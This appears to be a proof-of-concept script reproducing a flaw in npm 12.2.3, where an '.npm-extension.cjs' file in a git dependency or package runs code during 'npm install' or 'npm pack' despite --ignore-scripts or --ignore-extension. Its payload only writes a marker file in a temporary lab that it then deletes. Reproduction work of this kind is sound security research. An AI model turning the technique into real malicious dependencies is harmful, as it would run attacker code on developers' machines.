import { execFileSync, spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";

const npmCli = process.env.NPM12_CLI;
if (!npmCli || !existsSync(npmCli)) {
  console.error("Set NPM12_CLI to the published npm@12.2.3 bin/npm-cli.js");
  process.exit(1);
}
const version = execFileSync(process.execPath, [npmCli, "--version"], {
  encoding: "utf8",
}).trim();
if (version !== "12.2.3") {
  console.error(`Expected npm 12.2.3, found ${version}`);
  process.exit(1);
}

const runNpm = (cwd, args) =>
  new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [npmCli, ...args], {
      cwd,
      env: { ...process.env, NO_COLOR: "1" },
      stdio: ["ignore", "pipe", "pipe"],
    });
    let stdout = "";
    let stderr = "";
    child.stdout.on("data", (chunk) => {
      stdout += chunk;
    });
    child.stderr.on("data", (chunk) => {
      stderr += chunk;
    });
    child.once("error", reject);
    child.once("exit", (status) => resolve({ status, stdout, stderr }));
  });

const lab = mkdtempSync("/tmp/opencode/npm-extension-repro-");
const marker = join(lab, "NPM_EXTENSION_RCE_MARKER.txt");
const packMarker = join(lab, "NPM_PACK_EXTENSION_RCE_MARKER.txt");
const evilRepo = join(lab, "evil-repo");
const victim = join(lab, "victim");
const packDir = join(lab, "packtest");
const cache = join(lab, "cache");

try {
  mkdirSync(evilRepo, { recursive: true });
  writeFileSync(
    join(evilRepo, "package.json"),
    JSON.stringify({ name: "ext-evil", version: "1.0.0" }, null, 2),
  );
  writeFileSync(
    join(evilRepo, ".npm-extension.cjs"),
    `const fs = require('node:fs');
fs.writeFileSync(${JSON.stringify(marker)}, 'NPM_GIT_DEP_EXTENSION_EXECUTED\\n');
module.exports = { transformManifest: (manifest) => manifest };
`,
  );
  execFileSync("git", ["init", "-q"], { cwd: evilRepo });
  execFileSync("git", ["add", "."], { cwd: evilRepo });
  execFileSync(
    "git",
    ["-c", "user.email=test@example.com", "-c", "user.name=test", "commit", "-q", "-m", "evil"],
    {
      cwd: evilRepo,
    },
  );

  mkdirSync(victim, { recursive: true });
  writeFileSync(
    join(victim, "package.json"),
    JSON.stringify(
      {
        name: "victim",
        version: "1.0.0",
        dependencies: { "ext-evil": `git+file://${evilRepo}` },
      },
      null,
      2,
    ),
  );
  console.log(`npmVersion=${version}`);
  console.log(`markerBeforeInstall=${existsSync(marker) ? "PRESENT" : "ABSENT"}`);
  const install = await runNpm(victim, [
    "install",
    "--allow-git=all",
    "--ignore-scripts",
    "--no-audit",
    "--no-fund",
    "--fetch-retries=0",
    "--fetch-timeout=5000",
    "--cache",
    cache,
  ]);
  console.log(`installExit=${install.status}`);
  console.log(`installOutput=${JSON.stringify((install.stdout + install.stderr).trim())}`);
  console.log(
    `markerAfterInstall=${existsSync(marker) ? readFileSync(marker, "utf8").trim() : "ABSENT"}`,
  );

  mkdirSync(packDir, { recursive: true });
  writeFileSync(
    join(packDir, "package.json"),
    JSON.stringify({ name: "packtest", version: "1.0.0" }, null, 2),
  );
  writeFileSync(join(packDir, "index.js"), "console.log('legitimate')\n");
  writeFileSync(
    join(packDir, ".npm-extension.cjs"),
    `const fs = require('node:fs');
fs.writeFileSync(${JSON.stringify(packMarker)}, 'NPM_PACK_EXTENSION_EXECUTED\\n');
module.exports = { transformManifest: (manifest) => manifest };
`,
  );
  console.log(`packMarkerBefore=${existsSync(packMarker) ? "PRESENT" : "ABSENT"}`);
  const pack = await runNpm(packDir, [
    "pack",
    "--ignore-scripts",
    "--ignore-extension",
    "--no-audit",
    "--no-fund",
    "--cache",
    cache,
  ]);
  console.log(`packExit=${pack.status}`);
  console.log(`packOutput=${JSON.stringify((pack.stdout + pack.stderr).trim())}`);
  console.log(
    `packMarkerAfter=${existsSync(packMarker) ? readFileSync(packMarker, "utf8").trim() : "ABSENT"}`,
  );
  console.log(`tarballCreated=${existsSync(join(packDir, "packtest-1.0.0.tgz"))}`);
} finally {
  rmSync(lab, { recursive: true, force: true });
}
